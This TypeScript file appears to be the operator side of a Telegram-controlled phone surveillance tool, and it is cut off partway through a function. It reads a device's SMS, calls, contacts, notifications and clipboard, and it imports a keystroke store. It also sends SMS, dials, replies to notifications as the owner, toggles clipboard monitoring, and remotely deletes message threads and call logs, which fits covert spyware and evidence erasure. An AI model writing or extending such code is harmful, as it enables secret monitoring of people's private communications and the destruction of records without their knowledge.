import type { SessionUser } from '../../shared/types/index.js';
import { TYPE_PERMISSIONS } from '../../shared/types/index.js';
import { listMessages, deleteMessagesByThread, markThreadRead } from '../devices/message-repository.js';
import { listCalls, deleteCallByDeviceId, clearCalls } from '../devices/call-repository.js';
import { listContacts, deleteContactByDeviceId, clearContacts } from '../devices/contact-repository.js';
import { listNotifications, removeNotification, clearNotifications } from '../devices/notification-repository.js';
import { listClipboardEvents, lastClipboardText, deleteClipboardEvent, clearClipboardEvents } from '../devices/clipboard-repository.js';
import { listKeystrokes } from '../devices/keystroke-repository.js';
import { runDeviceCommand, commandOutcomeMessage } from './command-wait.js';
import { esc, na, fmtDate, fmtDuration } from './bot-views.js';
import { setList, getList, setMode, getChatState } from './bot-state.js';
import type { BotContext, Screen } from './bot-context.js';
import type { InlineKeyboard } from './telegram-api.js';

type Item = Record<string, unknown>;

export function hasPerm(user: SessionUser, envelopeType: string): boolean {
  const permission = TYPE_PERMISSIONS[envelopeType as keyof typeof TYPE_PERMISSIONS];
  return !permission || user.permissions.includes(permission);
}

export function permDenied(envelopeType: string): Screen {
  const permission = TYPE_PERMISSIONS[envelopeType as keyof typeof TYPE_PERMISSIONS];
  return { text: `⚠️ This feature requires the ${esc(permission ?? envelopeType)} permission.` };
}

function pageNav(callback: string, page: number, total: number, pageSize: number, back: { text: string; callback_data: string }): InlineKeyboard {
  const rows: { text: string; callback_data: string }[][] = [];
  const pages = Math.max(1, Math.ceil(total / pageSize));
  if (pages > 1) {
    const nav: { text: string; callback_data: string }[] = [];
    if (page > 0) nav.push({ text: '◀️ Prev', callback_data: `${callback}:${page - 1}` });
    if (page < pages - 1) nav.push({ text: `Next ▶️`, callback_data: `${callback}:${page + 1}` });
    rows.push(nav);
  }
  rows.push([back]);
  return { inline_keyboard: rows };
}

function shortText(value: unknown, max = 60): string {
  const s = String(value ?? '').replace(/\s+/g, ' ').trim();
  return s.length > max ? `${s.slice(0, max - 1)}…` : s;
}

interface SmsConversation {
  address: string;
  lastBody: string;
  lastDate: string;
  count: number;
  threadId: number | null;
}

const SMS_PAGE_SIZE = 10;

export function smsScreen(ctx: BotContext, deviceId: string, page: number): Screen {
  if (!hasPerm(ctx.session.sessionUser, 'sms')) return permDenied('sms');
  const { items, total } = listMessages(deviceId, 500);
  const conversations = new Map<string, SmsConversation>();
  for (const raw of items) {
    const m = raw as Item;
    const address = String(m.address ?? 'unknown');
    const existing = conversations.get(address);
    if (existing) {
      existing.count += 1;
      continue;
    }
    conversations.set(address, {
      address,
      lastBody: String(m.body ?? ''),
      lastDate: String(m.date ?? ''),
      count: 1,
      threadId: (m.threadId as number | null) ?? null,
    });
  }
  const list = [...conversations.values()].sort((a, b) => (a.lastDate < b.lastDate ? 1 : -1));
  const pages = Math.max(1, Math.ceil(list.length / SMS_PAGE_SIZE));
  const safePage = Math.min(Math.max(0, page), pages - 1);
  const slice = list.slice(safePage * SMS_PAGE_SIZE, safePage * SMS_PAGE_SIZE + SMS_PAGE_SIZE);
  setList(ctx.state, `smsc:${deviceId}`, slice);
  const rows = slice.map((c, i) => [
    { text: `💬 ${c.address}: ${shortText(c.lastBody, 30)}`, callback_data: `s:${deviceId}:${i}` },
  ]);
  if (list.length === 0) {
    return {
      text: '<b>💬 SMS</b>\n\nNo messages yet.',
      keyboard: smsActionsKeyboard(deviceId),
    };
  }
  const nav = pageNav(`smsp:${deviceId}`, safePage, list.length, SMS_PAGE_SIZE, { text: '⬅️ Device', callback_data: `dev:${deviceId}` });
  nav.inline_keyboard.splice(nav.inline_keyboard.length - 1, 0, smsActionButtons(deviceId));
  return { text: `<b>💬 SMS</b> (${list.length} chats, ${total} messages)`, keyboard: { inline_keyboard: [...rows, ...nav.inline_keyboard] } };
}

function smsActionButtons(deviceId: string): { text: string; callback_data: string }[] {
  return [
    { text: '🔄 Refresh', callback_data: `smsref:${deviceId}` },
    { text: '✍️ Send SMS', callback_data: `smssend:${deviceId}` },
  ];
}

function smsActionsKeyboard(deviceId: string): InlineKeyboard {
  return { inline_keyboard: [[...smsActionButtons(deviceId), { text: '⬅️ Device', callback_data: `dev:${deviceId}` }]] };
}

export function smsThreadScreen(ctx: BotContext, deviceId: string, index: number): Screen {
  const conversations = getList(ctx.state, `smsc:${deviceId}`);
  const conversation = conversations[index] as SmsConversation | undefined;
  if (!conversation) return { text: '⚠️ This conversation is no longer available. Open the SMS list again.' };
  const { items } = listMessages(deviceId, 200);
  const thread = items.filter((m) => String((m as Item).address) === conversation.address).slice(0, 10);
  setList(ctx.state, `smsm:${deviceId}`, thread);
  const lines = thread
    .map((raw) => {
      const m = raw as Item;
      const direction = m.type === 'sent' ? '➡️' : '⬅️';
      return `${direction} <i>${esc(fmtDate(m.date))}</i>\n${esc(String(m.body ?? ''))}`;
    })
    .reverse();
  return {
    text: [`<b>💬 ${esc(conversation.address)}</b>`, '', lines.length > 0 ? lines.join('\n\n') : 'No messages.'].join('\n'),
    keyboard: {
      inline_keyboard: [
        [
          { text: '✍️ Reply', callback_data: `srep:${deviceId}:${index}` },
          { text: '🗑️ Delete thread', callback_data: `sdel:${deviceId}:${index}` },
        ],
        [{ text: '✅ Mark read', callback_data: `sread:${deviceId}:${index}` }],
        [{ text: '⬅️ SMS list', callback_data: `smsp:${deviceId}:0` }],
      ],
    },
  };
}

export async function smsRefresh(ctx: BotContext, deviceId: string): Promise<Screen> {
  if (!hasPerm(ctx.session.sessionUser, 'sms')) return permDenied('sms');
  const outcome = await runDeviceCommand(ctx.session.sessionUser, deviceId, 'sms', 'list', { limit: 500 }, 15_000);
  const screen = smsScreen(ctx, deviceId, 0);
  return { text: `${commandOutcomeMessage(outcome, 'Refresh requested', 'Device offline. Command queued.', 'Refresh sent.')}\n\n${screen.text}`, keyboard: screen.keyboard };
}

export function smsReplyPrompt(ctx: BotContext, deviceId: string, index: number): Screen {
  const conversations = getList(ctx.state, `smsc:${deviceId}`);
  const conversation = conversations[index] as SmsConversation | undefined;
  if (!conversation) return { text: '⚠️ Conversation no longer available.' };
  setMode(ctx.chatId, 'sms_phone', { deviceId, address: conversation.address });
  return {
    text: `✍️ Reply to <b>${esc(conversation.address)}</b>\n\nSend the message text.`,
    keyboard: { inline_keyboard: [[{ text: '❌ Cancel', callback_data: `smsp:${deviceId}:0` }]] },
  };
}

export async function smsSendSubmit(ctx: BotContext, deviceId: string, address: string, body: string): Promise<Screen> {
  const outcome = await runDeviceCommand(ctx.session.sessionUser, deviceId, 'sms', 'send', { phone: address, message: body }, 15_000);
  return { text: commandOutcomeMessage(outcome, `SMS to ${esc(address)}`, `Device offline. SMS queued for ${esc(address)}`, `SMS sent to ${esc(address)}`) };
}

export async function smsDeleteThread(ctx: BotContext, deviceId: string, index: number): Promise<Screen> {
  const conversations = getList(ctx.state, `smsc:${deviceId}`);
  const conversation = conversations[index] as SmsConversation | undefined;
  if (!conversation) return { text: '⚠️ Conversation no longer available.' };
  const confirm = getChatState(ctx.chatId).data;
  confirm.pendingSmsDelete = conversation;
  return {
    text: `🗑️ Delete the whole thread with <b>${esc(conversation.address)}</b>?\n\nThe device deletes ${conversation.count} message(s) on next sync.`,
    keyboard: {
      inline_keyboard: [
        [{ text: '🗑️ Yes, delete', callback_data: `sdelyes:${index}` }],
        [{ text: '❌ Cancel', callback_data: `smsp:${deviceId}:0` }],
      ],
    },
  };
}

export async function smsDeleteThreadConfirm(ctx: BotContext, deviceId: string, index: number): Promise<Screen> {
  const conversations = getList(ctx.state, `smsc:${deviceId}`);
  const conversation = conversations[index] as SmsConversation | undefined;
  if (!conversation?.threadId) return { text: '⚠️ Conversation no longer available.' };
  deleteMessagesByThread(deviceId, conversation.threadId);
  const outcome = await runDeviceCommand(ctx.session.sessionUser, deviceId, 'sms', 'delete', { threadId: conversation.threadId }, 10_000);
  return {
    text: `${commandOutcomeMessage(outcome, 'Thread deletion', 'Device offline. Deletion queued.', 'Thread deleted on device')}\n\nRemoved from panel storage too.`,
    keyboard: smsActionsKeyboard(deviceId),
  };
}

export async function smsMarkRead(ctx: BotContext, deviceId: string, index: number): Promise<Screen> {
  const conversations = getList(ctx.state, `smsc:${deviceId}`);
  const conversation = conversations[index] as SmsConversation | undefined;
  if (!conversation?.threadId) return { text: '⚠️ Conversation no longer available.' };
  markThreadRead(deviceId, conversation.threadId);
  const outcome = await runDeviceCommand(ctx.session.sessionUser, deviceId, 'sms', 'mark_read', { threadId: conversation.threadId }, 10_000);
  return { text: commandOutcomeMessage(outcome, 'Mark read', 'Device offline. Mark read queued.', 'Thread marked as read') };
}

const CALLS_PAGE_SIZE = 10;

export function callsScreen(ctx: BotContext, deviceId: string, page: number): Screen {
  if (!hasPerm(ctx.session.sessionUser, 'calls')) return permDenied('calls');
  const { items, total } = listCalls(deviceId, 300);
  const pages = Math.max(1, Math.ceil(items.length / CALLS_PAGE_SIZE));
  const safePage = Math.min(Math.max(0, page), pages - 1);
  const slice = items.slice(safePage * CALLS_PAGE_SIZE, safePage * CALLS_PAGE_SIZE + CALLS_PAGE_SIZE);
  setList(ctx.state, `calls:${deviceId}`, slice);
  const typeIcon: Record<string, string> = { incoming: '📥', outgoing: '📤', missed: ' ❌', rejected: '🚫', unknown: '📞' };
  const rows = slice.map((raw, i) => {
    const c = raw as Item;
    const icon = typeIcon[String(c.type ?? 'unknown')] ?? '📞';
    const name = na(c.name) !== 'N/A' ? String(c.name) : String(c.number ?? '');
    return [{ text: `${icon} ${shortText(name, 24)} ${fmtDuration(c.duration as number)}`, callback_data: `c:${deviceId}:${i}` }];
  });
  if (rows.length === 0) {
    return {
      text: '<b>📞 Calls</b>\n\nNo call logs yet.',
      keyboard: callsActionsKeyboard(deviceId),
    };
  }
  const nav = pageNav(`callp:${deviceId}`, safePage, items.length, CALLS_PAGE_SIZE, { text: '⬅️ Device', callback_data: `dev:${deviceId}` });
  nav.inline_keyboard.splice(nav.inline_keyboard.length - 1, 0, [
    { text: '🔄 Refresh', callback_data: `callref:${deviceId}` },
    { text: '🧹 Clear all', callback_data: `callclear:${deviceId}` },
  ]);
  return { text: `<b>📞 Calls</b> (${total})`, keyboard: { inline_keyboard: [...rows, ...nav.inline_keyboard] } };
}

function callsActionsKeyboard(deviceId: string): InlineKeyboard {
  return {
    inline_keyboard: [
      [{ text: '🔄 Refresh', callback_data: `callref:${deviceId}` }, { text: '☎️ Dial', callback_data: `calldial:${deviceId}` }],
      [{ text: '🧹 Clear all', callback_data: `callclear:${deviceId}` }],
      [{ text: '⬅️ Device', callback_data: `dev:${deviceId}` }],
    ],
  };
}

export function callDetailScreen(ctx: BotContext, deviceId: string, index: number): Screen {
  const calls = getList(ctx.state, `calls:${deviceId}`);
  const call = calls[index] as Item | undefined;
  if (!call) return { text: '⚠️ Entry no longer available.' };
  return {
    text: [
      '<b>📞 Call</b>',
      '',
      `Number: <b>${esc(na(call.number))}</b>`,
      `Name: ${na(call.name)}`,
      `Type: ${na(call.type)}`,
      `Duration: ${fmtDuration(call.duration as number)}`,
      `Date: ${fmtDate(call.date)}`,
    ].join('\n'),
    keyboard: {
      inline_keyboard: [
        [{ text: '☎️ Dial again', callback_data: `cdialgo:${deviceId}:${encodeURIComponent(String(call.number ?? ''))}` }, { text: '🗑️ Delete', callback_data: `cdel:${deviceId}:${index}` }],
        [{ text: '⬅️ Calls', callback_data: `callp:${deviceId}:0` }],
      ],
    },
  };
}

export function callClearConfirm(ctx: BotContext, deviceId: string): Screen {
  if (!hasPerm(ctx.session.sessionUser, 'calls')) return permDenied('calls');
  const { total } = listCalls(deviceId);
  return {
    text: `🧹 Delete all call logs from panel storage (${total}) and ask the device to clear its log?`,
    keyboard: {
      inline_keyboard: [
        [{ text: '🧹 Yes, clear all', callback_data: `callcleyes:${deviceId}` }],
        [{ text: '❌ Cancel', callback_data: `callp:${deviceId}:0` }],
      ],
    },
  };
}

export async function callClearGo(ctx: BotContext, deviceId: string): Promise<Screen> {
  if (!hasPerm(ctx.session.sessionUser, 'calls')) return permDenied('calls');
  clearCalls(deviceId);
  const outcome = await runDeviceCommand(ctx.session.sessionUser, deviceId, 'calls', 'clear', {}, 12_000);
  return { text: `${commandOutcomeMessage(outcome, 'Clear call log', 'Device offline. Clear queued.', 'Call log cleared on device')}\n\nPanel storage cleared.` };
}

export async function callsRefresh(ctx: BotContext, deviceId: string): Promise<Screen> {
  if (!hasPerm(ctx.session.sessionUser, 'calls')) return permDenied('calls');
  const outcome = await runDeviceCommand(ctx.session.sessionUser, deviceId, 'calls', 'list', { limit: 500 }, 15_000);
  const screen = callsScreen(ctx, deviceId, 0);
  return { text: `${commandOutcomeMessage(outcome, 'Refresh requested', 'Device offline. Command queued.', 'Refresh sent')}\n\n${screen.text}`, keyboard: screen.keyboard };
}

export async function callDialStart(ctx: BotContext, deviceId: string, number?: string): Promise<Screen> {
  if (!hasPerm(ctx.session.sessionUser, 'calls')) return permDenied('calls');
  if (!number) {
    setMode(ctx.chatId, 'sms_phone', { deviceId, intent: 'dial' });
    return {
      text: '☎️ Dial\n\nSend the phone number.',
      keyboard: { inline_keyboard: [[{ text: '❌ Cancel', callback_data: `callp:${deviceId}:0` }]] },
    };
  }
  return {
    text: `☎️ Dial <b>${esc(number)}</b> on this device?`,
    keyboard: {
      inline_keyboard: [
        [{ text: '☎️ Yes, dial', callback_data: `cdialgo:${deviceId}:${encodeURIComponent(number)}` }],
        [{ text: '❌ Cancel', callback_data: `callp:${deviceId}:0` }],
      ],
    },
  };
}

export async function callDialGo(ctx: BotContext, deviceId: string, number: string): Promise<Screen> {
  const outcome = await runDeviceCommand(ctx.session.sessionUser, deviceId, 'calls', 'dial', { number }, 12_000);
  return { text: commandOutcomeMessage(outcome, `Dialing ${esc(number)}`, `Device offline. Dial queued for ${esc(number)}`, `Dialing ${esc(number)}`) };
}

export async function callDelete(ctx: BotContext, deviceId: string, index: number): Promise<Screen> {
  const calls = getList(ctx.state, `calls:${deviceId}`);
  const call = calls[index] as Item | undefined;
  if (!call) return { text: '⚠️ Entry no longer available.' };
  const callId = Number(call.id);
  if (Number.isFinite(callId)) deleteCallByDeviceId(deviceId, callId);
  const outcome = await runDeviceCommand(ctx.session.sessionUser, deviceId, 'calls', 'delete', { id: callId }, 10_000);
  return { text: `${commandOutcomeMessage(outcome, 'Call deletion', 'Device offline. Deletion queued.', 'Call deleted on device')}\n\nRemoved from panel storage.` };
}

const CONTACTS_PAGE_SIZE = 8;

export function contactsScreen(ctx: BotContext, deviceId: string, page: number): Screen {
  if (!hasPerm(ctx.session.sessionUser, 'contacts')) return permDenied('contacts');
  const { items, total } = listContacts(deviceId);
  const pages = Math.max(1, Math.ceil(items.length / CONTACTS_PAGE_SIZE));
  const safePage = Math.min(Math.max(0, page), pages - 1);
  const slice = items.slice(safePage * CONTACTS_PAGE_SIZE, safePage * CONTACTS_PAGE_SIZE + CONTACTS_PAGE_SIZE);
  setList(ctx.state, `contacts:${deviceId}`, slice);
  const rows = slice.map((raw, i) => {
    const c = raw as Item;
    return [{ text: `👤 ${shortText(c.name, 26)}`, callback_data: `ct:${deviceId}:${i}` }];
  });
  if (rows.length === 0) {
    return { text: '<b>👥 Contacts</b>\n\nNo contacts yet.', keyboard: contactsActionsKeyboard(deviceId) };
  }
  const nav = pageNav(`ctp:${deviceId}`, safePage, items.length, CONTACTS_PAGE_SIZE, { text: '⬅️ Device', callback_data: `dev:${deviceId}` });
  nav.inline_keyboard.splice(nav.inline_keyboard.length - 1, 0, [
    { text: '🔄 Refresh', callback_data: `ctref:${deviceId}` },
    { text: '➕ Add', callback_data: `ctadd:${deviceId}` },
    { text: '🧹 Clear all', callback_data: `ctclear:${deviceId}` },
  ]);
  return { text: `<b>👥 Contacts</b> (${total})`, keyboard: { inline_keyboard: [...rows, ...nav.inline_keyboard] } };
}

function contactsActionsKeyboard(deviceId: string): InlineKeyboard {
  return {
    inline_keyboard: [
      [{ text: '🔄 Refresh', callback_data: `ctref:${deviceId}` }, { text: '➕ Add', callback_data: `ctadd:${deviceId}` }],
      [{ text: '🧹 Clear all', callback_data: `ctclear:${deviceId}` }],
      [{ text: '⬅️ Device', callback_data: `dev:${deviceId}` }],
    ],
  };
}

export function contactDetailScreen(ctx: BotContext, deviceId: string, index: number): Screen {
  const contacts = getList(ctx.state, `contacts:${deviceId}`);
  const contact = contacts[index] as Item | undefined;
  if (!contact) return { text: '⚠️ Contact no longer available.' };
  return {
    text: [
      '<b>👤 Contact</b>',
      '',
      `Name: <b>${esc(na(contact.name))}</b>`,
      `Number: ${esc(na(contact.number))}`,
      `Email: ${na(contact.email)}`,
    ].join('\n'),
    keyboard: {
      inline_keyboard: [
        [{ text: '☎️ Dial', callback_data: `cdialgo:${deviceId}:${encodeURIComponent(String(contact.number ?? ''))}` }],
        [
          { text: '✏️ Edit', callback_data: `ctedit:${deviceId}:${index}` },
          { text: '🗑️ Delete', callback_data: `ctdel:${deviceId}:${index}` },
        ],
        [{ text: '⬅️ Contacts', callback_data: `ctp:${deviceId}:0` }],
      ],
    },
  };
}

export function contactClearConfirm(ctx: BotContext, deviceId: string): Screen {
  if (!hasPerm(ctx.session.sessionUser, 'contacts')) return permDenied('contacts');
  const { total } = listContacts(deviceId);
  return {
    text: `🧹 Delete all contacts from panel storage (${total}) and ask the device to clear its contacts?`,
    keyboard: {
      inline_keyboard: [
        [{ text: '🧹 Yes, clear all', callback_data: `ctcleyes:${deviceId}` }],
        [{ text: '❌ Cancel', callback_data: `ctp:${deviceId}:0` }],
      ],
    },
  };
}

export async function contactClearGo(ctx: BotContext, deviceId: string): Promise<Screen> {
  if (!hasPerm(ctx.session.sessionUser, 'contacts')) return permDenied('contacts');
  clearContacts(deviceId);
  const outcome = await runDeviceCommand(ctx.session.sessionUser, deviceId, 'contacts', 'clear', {}, 15_000);
  return { text: `${commandOutcomeMessage(outcome, 'Clear contacts', 'Device offline. Clear queued.', 'Contacts cleared on device')}\n\nPanel storage cleared.` };
}

export async function contactsRefresh(ctx: BotContext, deviceId: string): Promise<Screen> {
  if (!hasPerm(ctx.session.sessionUser, 'contacts')) return permDenied('contacts');
  const outcome = await runDeviceCommand(ctx.session.sessionUser, deviceId, 'contacts', 'list', { limit: 2000 }, 20_000);
  const screen = contactsScreen(ctx, deviceId, 0);
  return { text: `${commandOutcomeMessage(outcome, 'Refresh requested', 'Device offline. Command queued.', 'Refresh sent')}\n\n${screen.text}`, keyboard: screen.keyboard };
}

export function contactAddStart(ctx: BotContext, deviceId: string): Screen {
  setMode(ctx.chatId, 'contacts_add_name', { deviceId });
  return {
    text: '➕ Add contact\n\nSend the name.',
    keyboard: { inline_keyboard: [[{ text: '❌ Cancel', callback_data: `ctp:${deviceId}:0` }]] },
  };
}

export function contactEditStart(ctx: BotContext, deviceId: string, index: number): Screen {
  const contacts = getList(ctx.state, `contacts:${deviceId}`);
  const contact = contacts[index] as Item | undefined;
  if (!contact) return { text: '⚠️ Contact no longer available.' };
  setMode(ctx.chatId, 'contacts_add_name', {
    deviceId,
    editContactId: Number(contact.contactId ?? contact.id ?? 0) || null,
    addName: String(contact.name ?? ''),
    addNumber: String(contact.number ?? ''),
    addEmail: String(contact.email ?? ''),
  });
  return {
    text: [
      `✏️ Edit <b>${esc(na(contact.name))}</b>`,
      '',
      `Current: ${esc(na(contact.number))}${contact.email ? `, ${esc(String(contact.email))}` : ''}`,
      '',
      'Send the new name.',
    ].join('\n'),
    keyboard: { inline_keyboard: [[{ text: '❌ Cancel', callback_data: `ctp:${deviceId}:0` }]] },
  };
}

export async function contactAddSubmit(ctx: BotContext, deviceId: string, name: string, number: string, email: string): Promise<Screen> {
  const editContactId = Number(getChatState(ctx.chatId).data.editContactId ?? 0);
  if (editContactId > 0) {
    const outcome = await runDeviceCommand(
      ctx.session.sessionUser,
      deviceId,
      'contacts',
      'update',
      { contactId: editContactId, name, number, ...(email ? { email } : {}) },
      15_000,
    );
    return { text: commandOutcomeMessage(outcome, `Updating contact ${esc(name)}`, 'Device offline. Update queued.', `Contact ${esc(name)} updated`) };
  }
  const outcome = await runDeviceCommand(
    ctx.session.sessionUser,
    deviceId,
    'contacts',
    'add',
    { name, number, ...(email ? { email } : {}) },
    15_000,
  );
  return { text: commandOutcomeMessage(outcome, `Adding contact ${esc(name)}`, 'Device offline. Contact queued.', `Contact ${esc(name)} added`) };
}

export async function contactDelete(ctx: BotContext, deviceId: string, index: number): Promise<Screen> {
  const contacts = getList(ctx.state, `contacts:${deviceId}`);
  const contact = contacts[index] as Item | undefined;
  if (!contact) return { text: '⚠️ Contact no longer available.' };
  const contactId = Number(contact.contactId);
  if (Number.isFinite(contactId)) deleteContactByDeviceId(deviceId, contactId);
  const outcome = await runDeviceCommand(ctx.session.sessionUser, deviceId, 'contacts', 'delete', { contactId }, 10_000);
  return { text: `${commandOutcomeMessage(outcome, 'Contact deletion', 'Device offline. Deletion queued.', 'Contact deleted on device')}\n\nRemoved from panel storage.` };
}

const NOTIF_PAGE_SIZE = 8;

export function notificationsScreen(ctx: BotContext, deviceId: string, page: number): Screen {
  if (!hasPerm(ctx.session.sessionUser, 'notifications')) return permDenied('notifications');
  const { items, total } = listNotifications(deviceId, 200);
  const pages = Math.max(1, Math.ceil(items.length / NOTIF_PAGE_SIZE));
  const safePage = Math.min(Math.max(0, page), pages - 1);
  const slice = items.slice(safePage * NOTIF_PAGE_SIZE, safePage * NOTIF_PAGE_SIZE + NOTIF_PAGE_SIZE);
  setList(ctx.state, `notifs:${deviceId}`, slice);
  const rows = slice.map((raw, i) => {
    const n = raw as Item;
    return [{ text: `🔔 ${shortText(n.title ?? n.appName ?? n.packageName, 30)}`, callback_data: `n:${deviceId}:${i}` }];
  });
  const actions: { text: string; callback_data: string }[] = [
    { text: '🔄 Refresh', callback_data: `nref:${deviceId}` },
    { text: '🧹 Clear all', callback_data: `nclear:${deviceId}` },
  ];
  const actions2: { text: string; callback_data: string }[] = [
    { text: '📨 Send custom', callback_data: `nsend:${deviceId}` },
    { text: '🔓 Request access', callback_data: `notifreq:${deviceId}` },
    { text: '📊 Status', callback_data: `nstat:${deviceId}` },
  ];
  const nav = pageNav(`np:${deviceId}`, safePage, items.length, NOTIF_PAGE_SIZE, { text: '⬅️ Device', callback_data: `dev:${deviceId}` });
  return {
    text: `<b>🔔 Notifications</b> (${total})`,
    keyboard: { inline_keyboard: [actions, actions2, ...rows, ...nav.inline_keyboard] },
  };
}

export function notificationDetailScreen(ctx: BotContext, deviceId: string, index: number): Screen {
  const notifications = getList(ctx.state, `notifs:${deviceId}`);
  const notification = notifications[index] as Item | undefined;
  if (!notification) return { text: '⚠️ Notification no longer available.' };
  return {
    text: [
      '<b>🔔 Notification</b>',
      '',
      `App: ${na(notification.appName)}`,
      `Title: <b>${esc(na(notification.title))}</b>`,
      `Content: ${esc(na(notification.content))}`,
      `Package: ${na(notification.packageName)}`,
      `Posted: ${fmtDate(notification.postTime ?? notification.timestamp)}`,
    ].join('\n'),
    keyboard: {
      inline_keyboard: [
        [{ text: '↩️ Reply', callback_data: `nrep:${deviceId}:${index}` }, { text: '🧹 Clear', callback_data: `nclear1:${deviceId}:${index}` }],
        [{ text: '⬅️ Notifications', callback_data: `np:${deviceId}:0` }],
      ],
    },
  };
}

export async function notificationsRefresh(ctx: BotContext, deviceId: string): Promise<Screen> {
  if (!hasPerm(ctx.session.sessionUser, 'notifications')) return permDenied('notifications');
  const outcome = await runDeviceCommand(ctx.session.sessionUser, deviceId, 'notifications', 'fetch', {}, 15_000);
  const screen = notificationsScreen(ctx, deviceId, 0);
  return { text: `${commandOutcomeMessage(outcome, 'Fetch requested', 'Device offline. Command queued.', 'Fetch sent')}\n\n${screen.text}`, keyboard: screen.keyboard };
}

export async function notificationsClearAll(ctx: BotContext, deviceId: string): Promise<Screen> {
  if (!hasPerm(ctx.session.sessionUser, 'notifications')) return permDenied('notifications');
  clearNotifications(deviceId);
  const outcome = await runDeviceCommand(ctx.session.sessionUser, deviceId, 'notifications', 'clear', {}, 12_000);
  return { text: `${commandOutcomeMessage(outcome, 'Clear all', 'Device offline. Clear queued.', 'All notifications cleared on device')}\n\nPanel storage cleared.` };
}

export async function notificationClearOne(ctx: BotContext, deviceId: string, index: number): Promise<Screen> {
  const notifications = getList(ctx.state, `notifs:${deviceId}`);
  const notification = notifications[index] as Item | undefined;
  if (!notification) return { text: '⚠️ Notification no longer available.' };
  const packageName = String(notification.packageName ?? '');
  const notifKey = String(notification.id ?? '');
  if (packageName && notifKey) removeNotification(deviceId, packageName, notifKey);
  const outcome = await runDeviceCommand(
    ctx.session.sessionUser,
    deviceId,
    'notifications',
    'clear',
    { packageName, id: notifKey, ...(notification.tag ? { tag: notification.tag } : {}) },
    10_000,
  );
  return { text: commandOutcomeMessage(outcome, 'Notification clear', 'Device offline. Clear queued.', 'Notification cleared') };
}

export function notificationReplyPrompt(ctx: BotContext, deviceId: string, index: number): Screen {
  const notifications = getList(ctx.state, `notifs:${deviceId}`);
  const notification = notifications[index] as Item | undefined;
  if (!notification) return { text: '⚠️ Notification no longer available.' };
  setMode(ctx.chatId, 'notif_reply', { deviceId, packageName: notification.packageName, notifId: notification.id, notifTag: notification.tag, title: notification.title });
  return {
    text: `↩️ Reply to <b>${esc(na(notification.appName))}</b>\n\nSend the reply text.`,
    keyboard: { inline_keyboard: [[{ text: '❌ Cancel', callback_data: `np:${deviceId}:0` }]] },
  };
}

export async function notificationReplySubmit(ctx: BotContext, deviceId: string, text: string): Promise<Screen> {
  const data = getChatState(ctx.chatId).data;
  const outcome = await runDeviceCommand(
    ctx.session.sessionUser,
    deviceId,
    'notifications',
    'reply',
    { packageName: data.packageName, id: data.notifId, ...(data.notifTag ? { tag: data.notifTag } : {}), text },
    15_000,
  );
  return { text: commandOutcomeMessage(outcome, `Reply to ${esc(na(data.title))}`, 'Device offline. Reply queued.', 'Reply sent') };
}

export function notificationSendStart(ctx: BotContext, deviceId: string): Screen {
  setMode(ctx.chatId, 'notif_send_title', { deviceId });
  return {
    text: '📨 Send notification\n\nSend the title first.',
    keyboard: { inline_keyboard: [[{ text: '❌ Cancel', callback_data: `np:${deviceId}:0` }]] },
  };
}

export async function notificationSendSubmit(ctx: BotContext, deviceId: string, title: string, message: string): Promise<Screen> {
  const outcome = await runDeviceCommand(ctx.session.sessionUser, deviceId, 'notifications', 'send', { title, message }, 12_000);
  return { text: commandOutcomeMessage(outcome, 'Notification send', 'Device offline. Send queued.', 'Notification sent to device') };
}

export async function notificationRequestAccess(ctx: BotContext, deviceId: string): Promise<Screen> {
  if (!hasPerm(ctx.session.sessionUser, 'notifications')) return permDenied('notifications');
  const outcome = await runDeviceCommand(ctx.session.sessionUser, deviceId, 'notifications', 'request', {}, 15_000);
  return { text: commandOutcomeMessage(outcome, 'Notification access request', 'Device offline. Request queued.', 'Access requested on device. Grant it in the device notification settings.') };
}

export async function notificationStatusDetailed(ctx: BotContext, deviceId: string): Promise<Screen> {
  if (!hasPerm(ctx.session.sessionUser, 'notifications')) return permDenied('notifications');
  const outcome = await runDeviceCommand(ctx.session.sessionUser, deviceId, 'notifications', 'status', {}, 12_000);
  const data = outcome.data ?? {};
  const enabled = data.enabled === true;
  const connected = data.connected === true;
  const state = outcome.status === 'responded' ? (enabled ? (connected ? '🟢 Enabled, listener connected' : '🟡 Enabled, listener not connected') : '🔴 Access not granted') : commandOutcomeMessage(outcome, 'Notification status', 'Device offline. Status queued.', 'Status requested');
  return {
    text: ['<b>📊 Notification status</b>', '', state].join('\n'),
    keyboard: {
      inline_keyboard: [
        [{ text: '🔓 Request access', callback_data: `notifreq:${deviceId}` }],
        [{ text: '🔄 Refresh', callback_data: `nstat:${deviceId}` }],
        [{ text: '⬅️ Notifications', callback_data: `np:${deviceId}:0` }],
      ],
    },
  };
}

const CLIP_PAGE_SIZE = 8;

export function clipboardScreen(ctx: BotContext, deviceId: string, page: number): Screen {
  if (!hasPerm(ctx.session.sessionUser, 'clipboard')) return permDenied('clipboard');
  const { items, total } = listClipboardEvents(deviceId, 200);
  const pages = Math.max(1, Math.ceil(items.length / CLIP_PAGE_SIZE));
  const safePage = Math.min(Math.max(0, page), pages - 1);
  const slice = items.slice(safePage * CLIP_PAGE_SIZE, safePage * CLIP_PAGE_SIZE + CLIP_PAGE_SIZE);
  setList(ctx.state, `clip:${deviceId}`, slice);
  const rows = slice.map((raw, i) => {
    const c = raw as Item;
    return [{ text: `📋 ${shortText(c.text, 32)}`, callback_data: `cl:${deviceId}:${i}` }];
  });
  const nav = pageNav(`clip:${deviceId}`, safePage, items.length, CLIP_PAGE_SIZE, { text: '⬅️ Device', callback_data: `dev:${deviceId}` });
  nav.inline_keyboard.splice(nav.inline_keyboard.length - 1, 0, [{ text: '🧹 Clear events', callback_data: `clclear:${deviceId}` }]);
  return {
    text: [
      '<b>📋 Clipboard</b>',
      '',
      `Latest: <code>${esc(shortText(lastClipboardText(deviceId), 100) || 'N/A')}</code>`,
      `${total} events stored`,
    ].join('\n'),
    keyboard: {
      inline_keyboard: [
        [
          { text: '📥 Read now', callback_data: `clread:${deviceId}` },
          { text: '📝 Set', callback_data: `clset:${deviceId}` },
        ],
        [
          { text: '▶️ Monitor on', callback_data: `clmon:${deviceId}:1` },
          { text: '⏹️ Monitor off', callback_data: `clmon:${deviceId}:0` },
        ],
        [{ text: '📊 Monitor status', callback_data: `clipstat:${deviceId}` }],
        ...rows,
        ...nav.inline_keyboard,
      ],
    },
  };
}

export async function clipboardMonitorStatus(ctx: BotContext, deviceId: string): Promise<Screen> {
  if (!hasPerm(ctx.session.sessionUser, 'clipboard')) return permDenied('clipboard');
  const outcome = await runDeviceCommand(ctx.session.sessionUser, deviceId, 'clipboard', 'status', {}, 12_000);
  const running = outcome.data?.running === true;
